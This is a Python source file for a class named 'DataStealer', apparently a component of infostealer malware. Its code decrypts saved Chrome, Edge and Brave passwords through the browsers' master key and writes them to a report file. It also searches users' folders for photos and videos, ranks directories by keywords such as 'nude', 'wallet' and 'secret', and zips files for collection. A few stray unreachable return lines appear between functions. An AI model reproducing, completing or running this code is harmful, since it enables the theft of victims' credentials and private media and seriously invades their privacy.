import os
import json
import base64
import sqlite3
import shutil
import zipfile
import tempfile
from datetime import datetime
import traceback

# Safe imports
try:
    import win32crypt
    HAS_WIN32 = True
except ImportError:
    HAS_WIN32 = False

try:
    from Cryptodome.Cipher import AES
    HAS_AES = True
except ImportError:
    HAS_AES = False

HAS_CRYPTO = HAS_WIN32 and HAS_AES

class DataStealer:
    """Module for extracting passwords, images, and videos"""
    
    IMAGE_EXTS = ['.jpg', '.jpeg', '.png', '.gif', '.bmp', '.webp']
    VIDEO_EXTS = ['.mp4', '.mkv', '.avi', '.mov', '.wmv', '.flv']
    
    def __init__(self, config=None):
        self.config = config or {}
        self.pc_name = self.config.get("pc_name", "Unknown")
        self._errors = []
        
    def get_master_key(self, local_state_path):
        """Extract and decrypt the v10 master key"""
        if not os.path.exists(local_state_path):
            return None
        try:
            with open(local_state_path, "r", encoding="utf-8") as f:
                local_state = json.load(f)
            b64_key = local_state.get("os_crypt", {}).get("encrypted_key")
            if not b64_key:
                return None
            encrypted_key = base64.b64decode(b64_key)
            encrypted_key = encrypted_key[5:]
            if HAS_WIN32:
                master_key = win32crypt.CryptUnprotectData(encrypted_key, None, None, None, 0)[1]
                return master_key
        except Exception as e:
            self._errors.append(f"Master key error: {e}")
            return None
        return None

    def decrypt_password(self, encrypted_password, master_key):
        """Decrypt Chrome/Edge password (Safe version)"""
        if not encrypted_password:
            return ""
            
        try:
            prefix = encrypted_password[:3] if len(encrypted_password) >= 3 else b''
            
            # v20 App-Bound (Chrome 127+) -> Not supported in safe mode yet to avoid crash
            if prefix == b'v20':
                return "[v20 - Requires Update]"
            
            # v10/v11 AES-GCM
            if prefix in [b'v10', b'v11'] and HAS_AES and master_key:
                try:
                    iv = encrypted_password[3:15]
                    payload = encrypted_password[15:]
                    ciphertext = payload[:-16]
                    tag = payload[-16:]
                    cipher = AES.new(master_key, AES.MODE_GCM, nonce=iv)
                    decrypted = cipher.decrypt_and_verify(ciphertext, tag)
                    return decrypted.decode('utf-8', errors='replace')
                except:
                    # Try without verification
                    try:
                        cipher = AES.new(master_key, AES.MODE_GCM, nonce=iv)
                        return cipher.decrypt(payload)[:-16].decode('utf-8', errors='replace')
                    except:
                        pass
                    return "[v10 Error]"
            
            # Start DPAPI fallback
            if HAS_WIN32:
                try:
                    return win32crypt.CryptUnprotectData(encrypted_password, None, None, None, 0)[1].decode('utf-8', errors='replace')
                except:
                    pass
        except:
            pass
            
        return "[Decryption Failed]"

    def extract_browser_passwords(self, browser_name, profile_path):
        results = []
        try:
            login_data_path = os.path.join(profile_path, "Login Data")
            local_state_path = os.path.join(os.path.dirname(profile_path), "Local State")
            
            if not os.path.exists(login_data_path):
                return results

            master_key = self.get_master_key(local_state_path)
            
            # Copy to temp
            temp_dir = tempfile.gettempdir()
            temp_db = os.path.join(temp_dir, f"tmp_login_{os.getpid()}.db")
            
            try:
                shutil.copy2(login_data_path, temp_db)
                conn = sqlite3.connect(temp_db)
                cursor = conn.cursor()
                cursor.execute("SELECT action_url, username_value, password_value FROM logins")
                
                for url, user, enc_pass in cursor.fetchall():
                    if user:
                        password = self.decrypt_password(enc_pass, master_key)
                        results.append({
                            "browser": browser_name,
                            "url": url,
                            "user": user,
                            "pass": password
                        })
                conn.close()
            except Exception as e:
                self._errors.append(f"DB Error: {e}")
            finally:
                if os.path.exists(temp_db):
                    try: os.remove(temp_db)
                    except: pass
        except Exception as e:
            self._errors.append(f"Extract Error: {e}")
            
        return results

    def get_all_passwords(self):
        all_creds = []
        try:
            appdata = os.getenv("LOCALAPPDATA")
            browsers = {
                "Chrome": os.path.join(appdata, "Google", "Chrome", "User Data"),
                "Edge": os.path.join(appdata, "Microsoft", "Edge", "User Data"),
                "Brave": os.path.join(appdata, "BraveSoftware", "Brave-Browser", "User Data")
            }
            
            for name, path in browsers.items():
                if os.path.exists(path):
                    # Scan Default
                    default_path = os.path.join(path, "Default")
                    if os.path.exists(default_path):
                         all_creds.extend(self.extract_browser_passwords(f"{name} (Default)", default_path))
                    
                    # Scan Profiles
                    try:
                        for item in os.listdir(path):
                            if item.startswith("Profile "):
                                p_path = os.path.join(path, item)
                                all_creds.extend(self.extract_browser_passwords(f"{name} ({item})", p_path))
                    except:
                        pass
        except Exception as e:
            self._errors.append(f"Scan Error: {e}")
            
        return all_creds

        return found_files

    def find_files(self, extensions, max_files=100, stop_check=None):
        found_files = []
        try:
            user_profile = os.environ.get("USERPROFILE")
            target_dirs = ["Desktop", "Documents", "Pictures", "Downloads", "Videos"]
            
            for folder in target_dirs:
                if stop_check and stop_check(): return found_files
                folder_path = os.path.join(user_profile, folder)
                if not os.path.exists(folder_path):
                    continue
                    
                for root, dirs, files in os.walk(folder_path):
                    if stop_check and stop_check(): return found_files
                    
                    if "AppData" in root or "node_modules" in root:
                        continue
                        
                    for file in files:
                        ext = os.path.splitext(file)[1].lower()
                        if ext in extensions:
                            try:
                                full_path = os.path.join(root, file)
                                size_mb = os.path.getsize(full_path) / (1024 * 1024)
                                found_files.append({
                                    "name": file,
                                    "path": full_path,
                                    "size": f"{size_mb:.2f} MB",
                                    "folder": folder
                                })
                                if len(found_files) >= max_files:
                                    return found_files
                            except:
                                pass
        except:
            pass
        return found_files

        return interesting_dirs[:max_results]

    def find_interesting_directories(self, base_path=None, max_results=15, stop_check=None):
        """Scan for interesting directories (keywords, media heavy). Optional base_path."""
        interesting_dirs = []
        try:
            keywords = ['private', 'secret', 'hidden', 'backup', 'archive', 'pass', 'key', 'finance', 'wallet', 'crypto', 'xxx', 'sex', 'nude', 'dcim', 'camera', 'telegram', 'discord']
            
            # Roots to scan
            if base_path and os.path.exists(base_path):
                 scan_roots = [base_path]
            else:
                 user_profile = os.environ.get("USERPROFILE")
                 scan_roots = [
                    os.path.join(user_profile, "Desktop"),
                    os.path.join(user_profile, "Documents"),
                    os.path.join(user_profile, "Pictures"),
                    os.path.join(user_profile, "Videos"),
                    os.path.join(user_profile, "Downloads"),
                 ]
            
            for root_dir in scan_roots:
                if stop_check and stop_check(): return interesting_dirs
                if not os.path.exists(root_dir): continue
                
                for root, dirs, files in os.walk(root_dir):
                    if stop_check and stop_check(): return interesting_dirs
                    
                    # Skip system/junk dirs
                    if any(x in root.lower() for x in ['appdata', 'windows', 'program files', 'node_modules', '.git', 'vscode', 'venv']):
                        # Modifying dirs in-place to skip recursion
                        dirs[:] = [] 
                        continue
                        
                    folder_name = os.path.basename(root).lower()
                    score = 0
                    reasons = []
                    
                    # 1. Keyword Match
                    for kw in keywords:
                        if kw in folder_name:
                            score += 10
                            reasons.append(f"Name '{kw}'")
                            break 
                            
                    # 2. Content Analysis
                    img_count = 0
                    vid_count = 0
                    archive_count = 0
                    
                    for f in files:
                        ext = os.path.splitext(f)[1].lower()
                        if ext in self.IMAGE_EXTS: img_count += 1
                        elif ext in self.VIDEO_EXTS: vid_count += 1
                        elif ext in ['.zip', '.rar', '.7z']: archive_count += 1
                    
                    if img_count > 20:
                        score += 5
                        reasons.append(f"{img_count} imgs")
                    elif img_count > 50:
                         score += 10
                    
                    if vid_count > 5:
                        score += 5
                        reasons.append(f"{vid_count} vids")
                    
                    if archive_count > 3:
                        score += 3
                        reasons.append(f"{archive_count} zips")
                        
                    if score > 0:
                        interesting_dirs.append({
                            "path": root,
                            "name": os.path.basename(root),
                            "score": score,
                            "reason": ", ".join(reasons)
                        })
                        
        except Exception:
            pass
            
        # Sort by score desc
        interesting_dirs.sort(key=lambda x: x['score'], reverse=True)
        return interesting_dirs[:max_results]

    def zip_files(self, file_paths, output_zip, stop_check=None):
        try:
            with zipfile.ZipFile(output_zip, 'w', zipfile.ZIP_DEFLATED) as zipf:
                for file_path in file_paths:
                    if stop_check and stop_check():
                         # If stopped, we might want to close and remove the incomplete zip
                         return False
                    if os.path.exists(file_path):
                        zipf.write(file_path, os.path.basename(file_path))
            return True
        except:
            return False

    def create_password_report(self):
        creds = self.get_all_passwords()
        temp_dir = tempfile.gettempdir()
        report_file = os.path.join(temp_dir, f"passwords_{self.pc_name}.txt")
        
        try:
            with open(report_file, "w", encoding="utf-8") as f:
                f.write(f"=== PASSWORD REPORT: {self.pc_name} ===\n")
                f.write(f"Generated: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n\n")
                
                if creds:
                    for c in creds:
                        f.write(f"Browser: {c['browser']}\n")
                        f.write(f"URL: {c['url']}\n")
                        f.write(f"User: {c['user']}\n")
                        f.write(f"Pass: {c['pass']}\n")
                        f.write("-" * 30 + "\n")
                else:
                    f.write("No credentials found.\n")
                    
                f.write("\n=== ERRORS ===\n")
                for err in self._errors:
                    f.write(f"{err}\n")
        except:
            pass
            
        return report_file
